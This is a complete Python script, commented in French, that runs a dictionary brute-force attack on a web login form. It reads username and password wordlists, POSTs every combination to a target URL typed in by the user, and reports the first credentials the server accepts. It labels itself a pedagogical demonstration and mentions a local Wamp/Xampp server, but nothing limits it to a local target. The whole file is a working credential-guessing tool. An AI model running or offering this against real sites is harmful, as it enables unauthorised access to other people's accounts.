import requests
import os
import time

URL_CIBLE = input("Entrez l'URL de la cible : ")  
NOM_CHAMP_USER = "email"               
NOM_CHAMP_PASS = "password"               

def charger_dictionnaire(nom_fichier):
    """Charge les identifiants depuis un fichier texte."""
    if not os.path.exists(nom_fichier):
        print(f"Erreur : Le fichier '{nom_fichier}' est introuvable.")
        return []
    with open(nom_fichier, 'r', encoding='utf-8') as f:
        return [ligne.strip() for ligne in f]

def executer_bruteforce():
    print("=== DÉMONSTRATION PÉDAGOGIQUE : SÉCURITÉ WEB ===")
    
    fichier_users = input("Entrez le nom du fichier user : ")
    fichier_passwords = input("Entrez le nom du fichier password : ")

    users = charger_dictionnaire(fichier_users)
    passwords = charger_dictionnaire(fichier_passwords)

    if not users or not passwords:
        print("[!] Les listes sont vides ou introuvables. Fin du script.")
        return

    print(f"[*] Analyse prête : {len(users) * len(passwords):,} combinaisons à tester.")
    input("[!] Appuyez sur Entrée pour lancer l'envoi des requêtes HTTP...")
    
    compteur = 0
    temps_debut = time.time()

    with requests.Session() as session:
        for user in users:
            for pasw in passwords:
                compteur += 1

                donnees_formulaire = {
                    NOM_CHAMP_USER: user,
                    NOM_CHAMP_PASS: pasw
                }
                
                try:
                    reponse = session.post(URL_CIBLE, data=donnees_formulaire)
                
                    if "inexistant" not in reponse.text.lower() and reponse.status_code == 200:
                        temps_fin = time.time()
                        print(f"\n[+] IDENTIFIANTS TROUVÉS : {user} / {pasw}")
                        print(f"[+] Tentatives : {compteur}")
                        print(f"[+] Durée : {temps_fin - temps_debut:.2f} secondes")
                        return
                        
                except requests.exceptions.ConnectionError:
                    print("\n[!] Erreur : Impossible de contacter le serveur local. Vérifiez que Wamp/Xampp est démarré.")
                    return

                if compteur % 500 == 0:
                    print(f"[*] {compteur} requêtes envoyées...")

    print("\n[-] Fin du test : Aucune combinaison valide trouvée.")

if __name__ == "__main__":
    executer_bruteforce()
